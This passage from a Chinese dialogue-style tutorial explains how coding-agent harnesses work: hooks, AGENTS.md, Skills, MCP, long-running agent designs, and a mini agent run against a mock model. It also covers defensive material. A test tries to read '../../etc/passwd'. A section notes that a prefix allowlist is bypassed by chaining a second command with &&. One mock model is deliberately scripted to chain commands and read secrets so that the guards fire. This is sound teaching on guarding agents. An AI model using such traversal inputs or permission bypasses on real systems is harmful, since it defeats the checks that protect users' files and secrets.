| `SessionStart` / `SessionEnd` | 会话开始/结束 | 注入动态上下文（当前分支、未完成工单）；收尾清理 |
| `UserPromptSubmit` | 用户提交提示后 | 检查/改写提示；附加上下文 |
| `PreToolUse` | 工具执行前 | **拦截危险命令**、改写参数 |
| `PermissionRequest` | 弹审批时 | 自动批准/拒绝某些请求 |
| `PostToolUse` | 工具执行后 | 自动格式化、跑 lint，把问题反馈给模型 |
| `Stop` / `SubagentStop` | 模型想结束时 | **检查"测试是否通过"，没通过就不让停** |
| `PreCompact` | 压缩前 | 备份完整对话 |
| `Notification` | 需要人注意时 | 发桌面通知 |

Claude Code 的 hook 是外部命令，通过 stdin 接收 JSON 事件；退出码 2 表示阻止（错误信息会反馈给模型）。这里 stdin 是程序接收输入的标准入口，JSON 是一种用花括号写“键: 值”的通用数据格式，退出码是程序结束时交回的一个数字，通常 0 表示一切正常。表里的 lint 指自动检查代码风格和低级错误的工具。详见 [https://code.claude.com/docs/en/hooks](https://code.claude.com/docs/en/hooks)。

**少年**：这是 Claude Code 一家的玩法，还是大家都这样？

**导师**：其他 harness 也采用了类似机制：Codex 的 hooks 文档（[https://developers.openai.com/codex/hooks](https://developers.openai.com/codex/hooks)）中同样出现 `SessionStart`、`UserPromptSubmit`、`PreToolUse`、`PermissionRequest`、`PostToolUse`、`PreCompact`、`Stop`、`SubagentStop` 等事件；Cursor 通过 `hooks.json` 配置 `sessionStart`、`beforeSubmitPrompt`、`beforeShellExecution`、`preToolUse`、`afterFileEdit`、`stop` 等（[https://cursor.com/docs/agent/hooks](https://cursor.com/docs/agent/hooks)）；Gemini CLI 文档目录中也有 Hooks。

**少年**：那我那句“每次改完都跑 lint”该挂在哪？

**导师**：挂在 `PostToolUse` 上：每次编辑工具执行完，harness 自己去跑 lint，把问题反馈给模型。你刚才说的那回“没跑就说完成了”，挂在 `Stop` 上：模型想结束时检查测试是否通过，没通过就不让停。**为什么 hooks 重要**：模型是概率性的，“请每次改完都跑 lint”它可能忘；hook 是确定性的，**100% 会执行**。经验法则：**凡是“必须每次都做”的事，从提示词搬到 hook。**

**少年**：那 hook 岂不是越多越好？所有规矩都写成 hook 算了。

**导师**：不行。hook 是你写的代码，只会做写死的那件事，不会变通；“这个仓库的代码风格大概是什么样”“这块逻辑为什么这么设计”这种话写不成代码，还是得说给它听。说给它听的地方，就是项目说明文件。

**少年**：就是 AGENTS.md、CLAUDE.md、GEMINI.md 这些？它们到底是什么？

**导师**：仓库里的 Markdown 文件，写给 agent 看：构建命令、测试命令、代码风格、目录约定、禁区。Markdown 是一种用井号、短横线等符号标出标题和列表的纯文本写法。这份文件相当于新同事入职第一天拿到的那页“须知”：项目怎么启动、测试怎么跑、哪些地方不能动。各家的叫法和加载规则不太一样：

- AGENTS.md（https://agents.md/）：OpenAI 于 2025-08 发起的开放格式，已捐赠给 AAIF（Linux 基金会下的 Agentic AI Foundation），被 Codex、Cursor、GitHub Copilot、Gemini CLI、OpenCode 等广泛支持。
- Codex 的加载规则（https://developers.openai.com/codex/guides/agents-md）：在每个目录优先读 AGENTS.override.md，否则读 AGENTS.md；从仓库根一路走到当前工作目录，把找到的文件依次拼接（越深越具体、越靠后）；合并后总长受 project_doc_max_bytes 限制，默认 32 KiB。
- Claude Code 用 CLAUDE.md（以及 .claude/CLAUDE.md、个人的 CLAUDE.local.md、用户级 ~/.claude/CLAUDE.md），支持 @path 导入其他文件，还有模型自己写的"自动记忆"。按 2026-10 的官方文档，新版本 Claude Code 在工作目录及以上没有 CLAUDE.md 时会直接读取 AGENTS.md（https://code.claude.com/docs/en/memory）。
- Cursor 支持 .cursor/rules 下的项目规则（.mdc，可按路径匹配、手动调用或按相关性包含）、用户规则、团队规则和 AGENTS.md（https://cursor.com/docs/context/rules）。
- Gemini CLI 用 GEMINI.md。

**少年**：Codex 那条说默认 32 KiB，是多大？“依次拼接”又是什么效果？

**手算**：32 KiB 换算一下是 $32\times1024=32768$ 字节，超出的部分读不进去。字节是文件大小的单位，一个英文字母占 1 字节。

**导师**：“从仓库根一路走到当前目录依次拼接”的效果是：根目录的通用规矩在前，子目录的具体规矩在后，越靠后的越贴近你正在改的那块代码。

**少年**：那我那份几百行的说明文件，问题出在哪？

**导师**：出在又长又泛。**写好说明文件的原则**（综合 OpenAI《Harness engineering》与各家文档）有四条：

1. 短而像地图，不要像百科：OpenAI 团队把 AGENTS.md 控制在约 100 行，作为指向 docs/ 里详细文档的"目录"。
2. 写可执行的东西：确切的命令、路径、禁区，而不是"请写高质量代码"。
3. 分层：根目录放通用规则，子目录放局部规则。
4. 当作代码维护：过时的说明比没有更糟。

**少年**：可我那些经验不写进去放哪？“怎么写提交信息”“怎么排查超时”，都是真有用的东西。

**导师**：放进 **Skills（技能）**。Anthropic 于 2025-10 推出 Agent Skills，2025-12-18 作为开放标准发布（[https://agentskills.io/specification](https://agentskills.io/specification)）。一个技能就是一个文件夹，里面有必需的 `SKILL.md`（YAML 头部包含 `name` 和 `description`，正文是操作说明），以及可选的 `scripts/`、`references/`、`assets/`。核心思想是**渐进式披露（progressive disclosure）**：

| 层级 | 何时加载 | 规模（规范建议） |
| --- | --- | --- |
| 元数据：name + description | 启动时，所有技能都加载 | 约 100 token / 个 |
| SKILL.md 正文 | 模型判断需要该技能时 | 建议 < 5000 token |
| 附带文件、脚本 | 正文里提到、确实需要时 | 按需 |

“YAML 头部”是文件最上面用两行 --- 夹住的几行“键: 值”，后面代码实操的两段代码里都能看到实物。渐进式披露就像餐厅的菜单：菜单上每道菜只有名字和一句介绍，你点了哪道，后厨才把那道菜的完整做法拿出来，没人会把整本菜谱先念给你听。

**少年**：分三层加载，和我把它们全写进说明文件，能差多少？算给我看。

**手算**：装 100 个技能，启动时只加载元数据，大约 $100\times100=10000$ token。假如把每个技能的正文也一股脑塞进去，按每个 5000 token 的建议上限算，是 $100\times5000=500000$ token，很多模型的窗口都装不下，更别说干活了。

**导师**：这样可以装上百个技能而几乎不占上下文。技能是一种**程序性记忆**（第 7 章），也就是关于“怎么做一件事”的记忆。截至 2026-10，Claude Code（[https://code.claude.com/docs/en/skills](https://code.claude.com/docs/en/skills)，支持如 `context: fork` 让技能在子 agent 中运行、`disable-model-invocation` 只允许用户手动调用）、Codex（[https://developers.openai.com/codex/skills](https://developers.openai.com/codex/skills)，从当前目录到仓库根扫描每一级的 `.agents/skills`）、Gemini CLI、OpenCode、OpenClaw 都支持这一格式。括号里那些配置项现在不用记，知道各家都认同一种文件夹格式就够了。

**少年**：这有个漏洞吧。正文不加载，模型只看得到那一句 description。它要是凭这一句判断错了呢？

**导师**：会错，这就是渐进式披露的代价：省下的那几十万 token，是拿“只凭一句话做判断”换来的。所以那一句 description 得写准，怎么写在文末常见坑第 8 条。

**少年**：第一夜那张清单上还剩一个词没讲：MCP。技能教它怎么做事，可它要是得用我电脑外面的东西，比如去查一个数据库，怎么办？

**导师**：**MCP**（第 5 章）管的就是“连到外面去”。它是一套统一的插口标准，外部系统按这个标准包成一个 MCP 服务器；harness 启动时连接配置好的 MCP 服务器，用 `tools/list`（意思是“把你有的工具列给我”）拿到工具后注册进工具集（Claude Code 中命名为 `mcp__服务器__工具`）。它也有和技能一样的毛病，东西一多就占地方。Anthropic《Code execution with MCP》（[https://www.anthropic.com/engineering/code-execution-with-mcp](https://www.anthropic.com/engineering/code-execution-with-mcp)）指出：工具一多，把所有工具定义都塞进上下文会很贵；让 agent **写代码调用 MCP 工具**、按需发现工具，可以大幅减少 token。

**少年**：Skills、MCP、子 agent、hooks，再加上说明文件，五样东西我已经分不清谁该干什么了。

**导师**：**Skills vs MCP vs 子 agent vs hooks 怎么分工？** 按你想要的东西来查：

| 想要… | 用 |
| --- | --- |
| 教 agent "怎么做某类事"（流程、规范、脚本） | Skill |
| 让 agent 能"连到某个外部系统"（数据库、Jira、浏览器） | MCP |
| 让一段探索不污染主上下文 | 子 agent |
| 某件事**必须**每次发生/**绝不能**发生 | Hook / 权限规则 |
| 告诉 agent 这个仓库的规矩 | AGENTS.md / CLAUDE.md |

> **这一夜想明白的事**
>
> 说给模型听的话（说明文件、技能）它可能不照办，写成代码的事（hook、权限规则）一定发生。所以“必须每次都做”和“绝不能做”的事搬去 hook 和权限规则，说明文件只留一张短地图，经验装进按需加载的技能。


**这个办法在哪会崩**：这几样零件都只管一次会话之内的事。一个要干好几天的任务，会跨越很多个上下文窗口，每开一次新会话，agent 都是一张白纸：上一个会话装过什么环境、做完了哪几个功能、哪个做到一半，它全不知道。hook 钩得住动作，钩不住“失忆”。

## 第六夜：别人是怎么驾这匹马的（对应原 11.12–11.13、11.16）

少年打算让助手从零做一个完整的小应用，估计要跑好几天、开几十次会话。他手里的零件都齐了，却不知道该怎么拼。这一夜不讲新零件，看几支公开写过经验的团队是怎么拼的，再看一眼市面上的五个现成产品，最后留一个没有标准答案的问题。

**少年**：有没有人把“怎么搭 harness”这件事本身写成方法？

**导师**：有。“Harness engineering”（驭具工程）在 2026 年成为热词。下面是几篇一手文章的要点，是概括，非逐字。

先看 **Anthropic《Effective harnesses for long-running agents》（2025-11）**，[https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents](https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents)。它要解决的正是昨晚留下的问题：一个任务要跨越很多个上下文窗口（很多次会话）才能完成，每次新会话的 agent 都“失忆”。这像工厂里的倒班：夜班的人完全不知道白班干到哪了，唯一的办法是白班下班前把交接本写清楚。做法：

1. 初始化 agent（第一个会话）：搭环境，写 init.sh（如何启动项目）、进度文件 claude-progress.txt、一份功能清单（初始全部标记为未通过），做第一次 git 提交。
2. 编码 agent（之后每个会话）：先读进度文件和 git log，跑基本测试确认环境正常，一次只做一个功能，端到端验证后再标为通过，提交并更新进度。
3. 核心洞见：把"记忆"放在文件和 git 里，而不是上下文里；用清单防止 agent 过早宣布"全部完成"。

这里的 git 提交是给代码存一个带说明的版本，git log 是这些版本的记录；“端到端验证”是像真实用户那样把一个功能从头到尾走一遍，而不是只检查其中一个零件。

**少年**：第 3 条里“用清单防止 agent 过早宣布全部完成”，一张清单怎么拦得住它？

**导师**：清单一开始全部标成未通过，每一项要端到端验证过才能改成通过。它想说“全做完了”，清单上还有一排未通过摆在那里，这话就说不出口。这和 Stop hook 是一个思路：别信它嘴上说的，看记录。

第二篇是 **Anthropic《Harness design for long-running application development》（2026-03）**，[https://www.anthropic.com/engineering/harness-design-long-running-apps](https://www.anthropic.com/engineering/harness-design-long-running-apps)，配套代码 [https://github.com/anthropics/cwc-long-running-agents](https://github.com/anthropics/cwc-long-running-agents)。第四夜审核官引的就是它。要点：

- 三角色：规划者（把一句话需求扩成规格）→ 生成者（按"冲刺"实现）→ 评估者（用 Playwright MCP 像真实用户一样点击应用、按标准打分）。
- 冲刺合约（sprint contract）：每个冲刺开始前，生成者和评估者先就"做到什么算完成"达成一致。
- 配套仓库中评估者在全新上下文中运行、没有写权限、默认判定为不通过，必须找到证据才给通过。
- 简化原则：模型变强后，删掉不再需要的结构（例如上下文重置）。

“规格”是一份写清楚“要做成什么样”的文档，“冲刺”是一小段集中做完一批功能的工作周期。Playwright 是一个能用程序操控浏览器的工具，可以像真人一样点按钮、填表单、看页面，评估者靠它来“亲手试用”做出来的应用。

**少年**：评估者“默认判定为不通过”，这不是故意刁难吗？

**导师**：“默认判定为不通过”的用意是把举证责任压在通过这一边：评估者拿不出“确实能用”的证据，就不许放行。生成者自己看自己的作品总觉得差不多了，所以评估者要放在全新上下文里，还不给写权限，它只能挑毛病，没法顺手替人改掉了事。

第三篇是 **OpenAI《Harness engineering: leveraging Codex in an agent-first world》（2026-02-11）**，[https://openai.com/index/harness-engineering/](https://openai.com/index/harness-engineering/)。一个团队用约 5 个月、约 1,500 个 PR，构建了约 100 万行代码的产品，**没有手写代码**。人的工作从写代码转为**设计环境、写规格、建反馈回路**。要点：

1. AGENTS.md 是地图不是手册：约 100 行，指向 docs/ 里结构化的知识库。
2. 让 agent 能"看见"一切：每个 git worktree 都能独立启动应用；日志、指标、UI 对 agent 可读（agent-legible）。
3. 用机械方式强制架构：自定义 linter 和结构测试，报错信息里直接写修复方法——错误信息本身就是给 agent 的提示。
4. agent 审 agent：让 agent 审查自己的改动、请求其他 agent 评审、迭代到评审满意。
5. 持续"收垃圾"：定期让 agent 清理偏离约定的代码。

第 2 条里的 git worktree 是同一个仓库的另一份独立工作目录，几个 agent 各占一份，同时改代码也互不干扰。第 3 条里的 linter 是自动检查代码是否守规矩的程序。开头那段里的 PR（pull request）是一次请别人审核后并入仓库的改动。

**少年**：“报错信息里直接写修复方法”，报错不就是报错吗，有什么讲究？

**导师**：差别可以这样体会：报错只写“格式错误”，agent 得自己猜；写成“第 12 行缩进应为 4 个空格”，它照着改就行。报错是 agent 下一轮要读的文字，那它就是一段提示词，值得当提示词来写。

还有两篇是 **Anthropic《Building agents with the Claude Agent SDK》与《Claude Code sandboxing》**，[https://www.anthropic.com/engineering/building-agents-with-the-claude-agent-sdk](https://www.anthropic.com/engineering/building-agents-with-the-claude-agent-sdk)、[https://www.anthropic.com/engineering/claude-code-sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing)：前者把 agent 循环概括为“收集上下文 → 采取行动 → 验证工作 → 重复”；后者解释了为什么用操作系统级沙箱减少审批打扰。

**少年**：四五篇文章，能不能压成一张单子？

**导师**：归纳成 harness engineering 十条原则：

1. 反馈回路第一：测试、类型检查、lint、截图、评估者——没有可靠反馈，agent 无法自我纠正。
2. 把知识放进仓库：说明文件、文档、进度文件、git 历史；不要只存在人脑或聊天记录里。
3. 必须发生的事用代码强制（hooks、linter、权限），不要只写在提示词里。
4. 错误信息即提示词：工具和 linter 的报错要告诉 agent "下一步怎么修"。
5. 最小权限 + 沙箱：先限制破坏半径，再减少审批打扰。
6. 小步提交、可回滚：一次一个功能，频繁提交。
7. 保护上下文：子 agent 做探索，压缩旧历史，渐进式披露技能。
8. 验证与生成分离：评估者用干净上下文、默认不通过。
9. 一切可观测：完整轨迹日志（第 14 章）。
10. 随模型升级做减法：定期检查哪些结构已经不必要。

这十条大多你都见过了：第 1 条是第一夜说的反馈信号，第 3、4 条是昨晚的 hook 和这一夜的报错，第 5 条是第三夜，第 7 条是第四夜和昨晚。第 1 条里的类型检查，是自动核对“该放数字的地方有没有放成文字”这类错误的工具。

**少年**：那市面上那几个产品，这些零件是不是都有？我该挑哪个？

**导师**：看五个代表性 harness 的对比，截至 2026-10，以官方文档为准。

|  | Claude Code | Codex CLI | Cursor（Agent） | Gemini CLI | OpenCode |
| --- | --- | --- | --- | --- | --- |
| 出品 / 许可 | Anthropic / 商业 | OpenAI / 开源 Apache-2.0（Rust） [https://github.com/openai/codex](https://github.com/openai/codex) | Anysphere / 商业 | Google / 开源 Apache-2.0 [https://github.com/google-gemini/gemini-cli](https://github.com/google-gemini/gemini-cli) | 社区（anomalyco）/ 开源 MIT [https://github.com/anomalyco/opencode](https://github.com/anomalyco/opencode) |
| 形态 | 终端、IDE、桌面、Web、SDK | 终端、IDE、云端、SDK | 编辑器、CLI、云端 agent | 终端 | 终端 TUI、桌面等 |
| 项目说明 | CLAUDE.md（无 CLAUDE.md 时读 AGENTS.md） | AGENTS.md（含 override，32 KiB 默认上限） | .cursor/rules、AGENTS.md | GEMINI.md | AGENTS.md（rules） |
| 权限/沙箱 | deny→ask→allow 规则 + 多种模式；Seatbelt / bubblewrap 沙箱 | 沙箱模式 × 审批策略；默认断网 | 审批与自动运行设置（详见文档） | 沙箱、策略引擎、计划模式 | 权限配置；Plan / Build 两种主 agent，Tab 切换 |
| 子 agent | 有（含内置 Explore、Plan） | 有 | 有 | 有 | 有（agents 配置） |
| Hooks | 有（十余种事件） | 有 | 有（hooks.json） | 有 | 通过插件（plugins）扩展 |
| Skills | 有 | 有（`.agents/skills`） | 有 | 有（Agent Skills） | 有 |
| MCP | 有 | 有 | 有 | 有 | 有 |
| 文档 | [https://code.claude.com/docs](https://code.claude.com/docs) | [https://developers.openai.com/codex](https://developers.openai.com/codex) | [https://cursor.com/docs](https://cursor.com/docs) | [https://geminicli.com/docs](https://geminicli.com/docs) | [https://opencode.ai/docs](https://opencode.ai/docs) |

补充说明：Gemini CLI 文档首页的横幅写着，对未付费层级和 Google One 用户，Gemini CLI 已被 Antigravity CLI 取代（2026-06-18 起）。这些产品迭代极快，表中“有”只表示截至 2026-10 文档中存在该机制，具体行为请查当前文档。至于挑哪个，这张表答不了：零件大家都有，差别在细节和你手上的模型、仓库，得自己试。

**少年**：我看明白了。五家都是一个路子：给模型一套工具，放开让它自己探索、自己改、自己跑。看来要让模型自动修真实项目里的 bug，就该这么做。

**导师**：就这五个产品看，是的。循环加工具加护栏，放手让模型自己决定下一步，这条路五家都走通了，是现在的主流做法。

**审核官**：“主流”只说了产品这一头。让模型自动修真实项目里的 bug，学术界有两种做法，正好对应上一章“agent 还是工作流”的那道选择题。工作流就是步骤由人事先写死、模型只管做好每一步的做法。

- Agent 式：SWE-agent、OpenHands（Wang 等，2024）让模型自由地探索、编辑、执行。
- Agentless（Xia 等，2024）：固定三步——定位 → 修复 → 验证。在当时用更低的成本取得了有竞争力的结果，提醒我们：结构化的流程有时比自由的 agent 更划算（呼应第 10 章"workflow vs agent"）。

你们说的那条路是第一种。第二种根本不让模型自己决定下一步，步骤是人写死的，在当时照样拿到了有竞争力的结果，花的钱还更少。

**少年**：那到底该选哪种？

**审核官**：没有通用答案。课件给的说法是“结构化的流程有时比自由的 agent 更划算”，注意是“有时”，而且说的是“在当时”。再加上十条原则里的最后一条，随模型升级做减法：今天必须有的结构，换一代模型可能就是累赘，第四夜那个被拆掉的上下文重置就是例子。至于 Agentless 的结论放到今天更强的模型上还成不成立，课件里没给数据，我不替它下结论。

**导师**：学术界那一头我漏了。这六个晚上讲的零件是一个工具箱，不是一张必须全部装上的清单。

> **这一夜想明白的事**
>
> 把 harness 搭好的那些团队，做的是同几件事：让反馈可靠，把记忆放进文件和 git，把必须发生的事写成代码，让验证的和生成的分开。而且结构不是越多越好，模型变强了要往下拆，流程能写死的时候未必需要一个自由的 agent。


**留给你的问题**：你现在手上用的那个编程助手，它的 harness 里哪一样结构是在替模型的毛病兜底？如果明天换一个更强的模型，你会先试着拆掉哪一样，又拿什么证据判断拆对了？

## 开头三个问题的答案

1. 缓存那段 $0.3\times\frac{48000}{1000000}=0.0144$ 元，新增的 2000 token 是 $3\times\frac{2000}{1000000}=0.006$ 元，合计 0.0204 元。开头改一个字，前缀缓存全部作废，50000 token 全按原价，是 0.15 元，贵了七倍多。第二夜讲的。
2. 规则按 deny、ask、allow 的顺序求值，读 .env 先命中 deny，直接拒绝，轮不到那条 allow。`bash(python -m unittest*)` 末尾的星号表示“后面随便是什么”，所以后面用 && 拖一条别的命令也匹配，前缀白名单拦不住命令串联；要靠 PreToolUse hook、deny 规则和沙箱多层防御。第三夜讲的，hook 本身在第五夜。
3. 启动时只加载每个技能的 name 和 description，约 $100\times100=10000$ token；正文全塞进去是 $100\times5000=500000$ token。模型是概率性的，写在说明文件里的话只是上下文，它可能忘；hook 是确定性的，100% 会执行，所以必须每次都做的事要搬到 hook。第五夜讲的，“说明文件只是请求”在第三夜。

## 代码实操

这一节对应原笔记 11.14、11.15 两节的代码。两份代码把六个晚上讲过的零件各实现了一遍，原文解读里提到的“11.4–11.11”对应第二夜到第五夜，“11.6 的流程图”就是第三夜那张 rm -rf build/ 的流程。

### 代码一：最小编程 agent（复习）

导师先拿出一份最小的版本，让少年对着第三夜和第五夜的内容找零件。

先看一个最小的版本：路径安全检查、带行号的读、"唯一出现"的编辑、带超时的测试、技能渐进加载。

这份代码故意造了一个有毛病的求平均值函数 mean，再让 agent 去修。毛病有两个。一是多加了 1：$[1,2,3]$ 的平均值应该是 $\frac{1+2+3}{3}=2$，它算出来是 $2+1=3$。二是没考虑空列表：列表为空时长度是 0，除以 0 程序会直接报错，而测试期望它返回 0。和上一章一样，这里的"模型"是个写死剧本的假模型（MockLLM），不花钱、不联网也能跑。

```python
# 文件: ch11_coding_agent.py —— 迷你编程 agent harness：文件工具、精确编辑、跑测试、权限、AGENTS.md、Skills 渐进加载
import pathlib
import re
import subprocess
import sys
import tempfile

from agentkit import MockLLM, assistant_tool_calls, tool_results
from toolkit import ToolRegistry, print_events, run_agent, tool

# ---------- 0. 准备一个有 bug 的小仓库 ----------
repo = pathlib.Path(tempfile.mkdtemp(prefix="repo_"))
(repo / "mathutil.py").write_text("def mean(xs):\n    return sum(xs) / len(xs) + 1\n", encoding="utf-8")
(repo / "test_mathutil.py").write_text(
    "import unittest\nfrom mathutil import mean\n\nclass T(unittest.TestCase):\n"
    "    def test_mean(self):\n        self.assertEqual(mean([1, 2, 3]), 2)\n\n"
    "    def test_empty(self):\n        self.assertEqual(mean([]), 0)\n", encoding="utf-8")
(repo / "AGENTS.md").write_text("# 项目约定\n- 测试命令：python -m unittest -q\n- 修改后必须跑测试\n", encoding="utf-8")
skill_dir = repo / ".agents/skills/python-debugging"
skill_dir.mkdir(parents=True)
(skill_dir / "SKILL.md").write_text(
    "---\nname: python-debugging\ndescription: 修复 Python 测试失败时使用。给出定位与最小修改的步骤。\n---\n"
    "# 调试步骤\n1. 先跑测试看报错\n2. 读相关源码\n3. 做最小修改，处理边界情况（如空列表）\n4. 再跑测试确认\n", encoding="utf-8")


def safe_path(p):
    """所有路径必须在仓库内——防止 ../../etc/passwd 这类越界访问。"""
    full = (repo / p).resolve()
    if not full.is_relative_to(repo.resolve()):
        raise PermissionError(f"路径越界: {p}")
    return full


# ---------- 1. 工具 ----------
@tool
def list_files() -> str:
    """列出仓库中的文件。"""
    return "\n".join(str(p.relative_to(repo)) for p in sorted(repo.rglob("*")) if p.is_file() and "__pycache__" not in str(p))


@tool
def read_file(path: str) -> str:
    """读取文件内容（带行号）。

    Args:
        path: 相对仓库根目录的路径
    """
    lines = safe_path(path).read_text(encoding="utf-8").splitlines()
    return "\n".join(f"{i + 1:4}| {l}" for i, l in enumerate(lines))


@tool(dangerous=True)
def edit_file(path: str, old: str, new: str) -> str:
    """把文件中唯一出现的 old 文本替换为 new。old 必须与原文完全一致且只出现一次。

    Args:
        path: 文件路径
        old: 要替换的原文片段
        new: 替换后的文本
    """
    f = safe_path(path)
    text = f.read_text(encoding="utf-8")
    n = text.count(old)
    if n != 1:  # 要求唯一匹配：避免改错地方，这是 Claude Code / Codex 类工具的常见设计
        return f"错误：old 在文件中出现了 {n} 次，必须恰好 1 次。请提供更多上下文。"
    f.write_text(text.replace(old, new), encoding="utf-8")
    return f"已修改 {path}"


@tool
def run_tests() -> str:
    """运行项目测试，返回结果摘要。"""
    r = subprocess.run([sys.executable, "-m", "unittest", "-q"], cwd=repo, capture_output=True, text=True, timeout=60)
    out = (r.stdout + r.stderr).strip()
    return ("通过 ✅\n" if r.returncode == 0 else "失败 ❌\n") + out[-800:]


# ---------- 2. Skills：启动时只把 name+description 放进系统提示，正文按需加载 ----------
def discover_skills():
    skills = {}
    for md in repo.glob(".agents/skills/*/SKILL.md"):
        front = re.search(r"^---\n(.*?)\n---\n(.*)$", md.read_text(encoding="utf-8"), re.S)
        meta = dict(line.split(": ", 1) for line in front.group(1).splitlines())
        skills[meta["name"]] = {"description": meta["description"], "body": front.group(2)}
    return skills


SKILLS = discover_skills()


@tool
def load_skill(name: str) -> str:
    """加载某个技能的完整说明。

    Args:
        name: 技能名
    """
    return SKILLS[name]["body"]


system_prompt = ("你是编程 agent，在用户仓库里工作。\n# 项目说明 (AGENTS.md)\n" + (repo / "AGENTS.md").read_text(encoding="utf-8")
                 + "\n# 可用技能（需要时用 load_skill 加载正文）\n"
                 + "\n".join(f"- {n}: {s['description']}" for n, s in SKILLS.items()))
print(system_prompt, "\n")


# ---------- 3. 假模型：模拟一个会按"读→跑→改→验证"工作的编程模型 ----------
def coder_policy(messages, tools):
    done = tool_results(messages)
    names = [n for n, _ in done]
    if "load_skill" not in names:
        return assistant_tool_calls(("load_skill", {"name": "python-debugging"}))
    if "run_tests" not in names:
        return assistant_tool_calls(("run_tests", {}))
    if "read_file" not in names:
        return assistant_tool_calls(("read_file", {"path": "mathutil.py"}))
    if "edit_file" not in names:
        return assistant_tool_calls(("edit_file", {"path": "mathutil.py", "old": "    return sum(xs) / len(xs) + 1",
                                                   "new": "    if not xs:\n        return 0\n    return sum(xs) / len(xs)"}))
    if names.count("run_tests") < 2:
        return assistant_tool_calls(("run_tests", {}))
    return "已修复：去掉多余的 +1，并处理空列表返回 0。测试全部通过。"


# ---------- 4. 权限：危险工具（写文件）需要批准。这里模拟用户点了"允许" ----------
def approve(name, args):
    print(f"  🔐 请求批准 {name}: {args[:60]}... → 允许")
    return True


reg = ToolRegistry([list_files, read_file, edit_file, run_tests, load_skill])
final, _ = run_agent(MockLLM(coder_policy), reg,
                     [{"role": "system", "content": system_prompt}, {"role": "user", "content": "测试挂了，帮我修好。"}],
                     on_event=print_events, approve=approve, max_steps=10)
print("最终:", final)
print("修改后的文件:\n" + (repo / "mathutil.py").read_text(encoding="utf-8"))
print("越界访问测试:", reg.call("read_file", '{"path": "../../etc/passwd"}'))

import shutil
shutil.rmtree(repo)  # 清理临时仓库
```

运行输出如下。前几行是拼好的系统提示，之后每个扳手图标是一次工具调用，箭头后面是工具返回的内容（太长的被截断了）；临时仓库的文件夹名是随机生成的，每次运行都不一样：

```text
你是编程 agent，在用户仓库里工作。
# 项目说明 (AGENTS.md)
# 项目约定
- 测试命令：python -m unittest -q
- 修改后必须跑测试

# 可用技能（需要时用 load_skill 加载正文）
- python-debugging: 修复 Python 测试失败时使用。给出定位与最小修改的步骤。 

  🔧 load_skill({"name": "python-debugging"}) -> # 调试步骤
1. 先跑测试看报错
2. 读相关源码
3. 做最小修改，处理边界情况（如空列表）
4. 再跑测试确认

  🔧 run_tests({}) -> 失败 ❌
"/tmp/repo_ylt9hazp/test_mathutil.py", line 9, in test_empty
    self.asser
  🔧 read_file({"path": "mathutil.py"}) ->    1| def mean(xs):
   2|     return sum(xs) / len(xs) + 1
  🔐 请求批准 edit_file: {"path": "mathutil.py", "old": "    return sum(xs) / len(xs)... → 允许
  🔧 edit_file({"path": "mathutil.py", "old": "    return sum(xs) / len(xs) + 1", "new": "    if not xs:\n        return 0\n    return sum(xs) / len(xs)"}) -> 已修改 mathutil.py
  🔧 run_tests({}) -> 通过 ✅
----------------------------------------------------------------------
Ran 
  💬 已修复：去掉多余的 +1，并处理空列表返回 0。测试全部通过。
最终: 已修复：去掉多余的 +1，并处理空列表返回 0。测试全部通过。
修改后的文件:
def mean(xs):
    if not xs:
        return 0
    return sum(xs) / len(xs)

越界访问测试: 错误：工具执行失败 PermissionError: 路径越界: ../../etc/passwd
```

**逐段解释：**

1. 用 tempfile 建一个有 bug 的小仓库：mean 多加了 1，也没处理空列表；还放了一个 AGENTS.md 和一个符合规范目录结构（.agents/skills/<名字>/SKILL.md）的技能。
2. safe_path 把所有路径限制在仓库内，../../etc/passwd 会被拒绝（最后一行输出）。read_file 带行号输出（ACI 思想）。edit_file 标记为 dangerous，并要求 old 恰好出现一次。run_tests 用子进程跑测试并设置超时，只返回输出的末尾部分。
3. discover_skills 解析 SKILL.md 的 YAML 头部；系统提示里只放名字和描述，正文由 load_skill 按需加载。
4. 假模型按"加载技能 → 跑测试 → 读代码 → 修改 → 再跑测试"的顺序工作。
5. approve 模拟用户在审批卡片上点"允许"。

第 2 条里的"路径越界"是什么意思？路径里的 .. 表示"上一级文件夹"，所以 ../../etc/passwd 是想从仓库往上爬两层，去读系统里的敏感文件。safe_path 的做法是先把路径算成完整地址，再检查它是不是还在仓库文件夹里面，不在就拒绝。

### 代码二：从零写一个迷你 harness

第二份代码是把六夜的东西拼到一起。第三夜审核官说的那个串联命令的反例、第四夜说的压缩，在输出里都能找到对应的那一行。

这一版把 11.4–11.11 的所有机制都实现一遍（约 250 行，仅依赖标准库和第 0 章的 `agentkit`）：权限规则 + 模式、hooks（PreToolUse / PostToolUse / Stop）、分层 AGENTS.md、Skills 渐进披露、子 agent、上下文压缩、MCP 风格外部工具、轨迹日志。为了让每种机制都"被触发一次"，假模型被设计成会做一些坏事（串联命令、读密钥、偷懒想提前结束）。

这回要修的是求中位数的函数 median。中位数是把一组数从小到大排好后，正中间的那个；个数是偶数时没有"正中间"，就取中间两个的平均。有毛病的写法是排好序后直接取下标为"长度整除 2"的那个元素。个数为奇数时没问题：$[3,1,2]$ 排序成 $[1,2,3]$，长度 3，整除 2 得 1，取下标 1（下标从 0 数起）正好是 2。个数为偶数时就错了：$[4,1,3,2]$ 排序成 $[1,2,3,4]$，长度 4，整除 2 得 2，取下标 2 得到 3，而正确答案是 $\frac{2+3}{2}=2.5$。

```python
# 文件: ch11_mini_harness.py —— 从零写一个"迷你 harness"：把模型变成能干活的编程 agent 的那层外壳
# 包含：agent 循环、工具注册、权限规则(allow/ask/deny)+模式、沙箱化命令执行、hooks(PreToolUse/PostToolUse/Stop)、
#       AGENTS.md 分层加载、Skills 渐进披露、子 agent、上下文压缩、MCP 风格外部工具、JSONL 轨迹。
import fnmatch
import json
import os
import pathlib
import subprocess
import sys
import tempfile

from agentkit import MockLLM, approx_tokens, assistant_text, assistant_tool_calls, messages_tokens

# =============== 0. 一个有 bug 的小仓库（真实文件，真实测试） ===============
ROOT = pathlib.Path(tempfile.mkdtemp(prefix="harness_"))
(ROOT / "src").mkdir()
(ROOT / "src/stats.py").write_text("def median(xs):\n    xs = sorted(xs)\n    return xs[len(xs) // 2]\n")
(ROOT / "test_stats.py").write_text(
    "import unittest\nfrom src.stats import median\n\nclass T(unittest.TestCase):\n"
    "    def test_odd(self): self.assertEqual(median([3, 1, 2]), 2)\n"
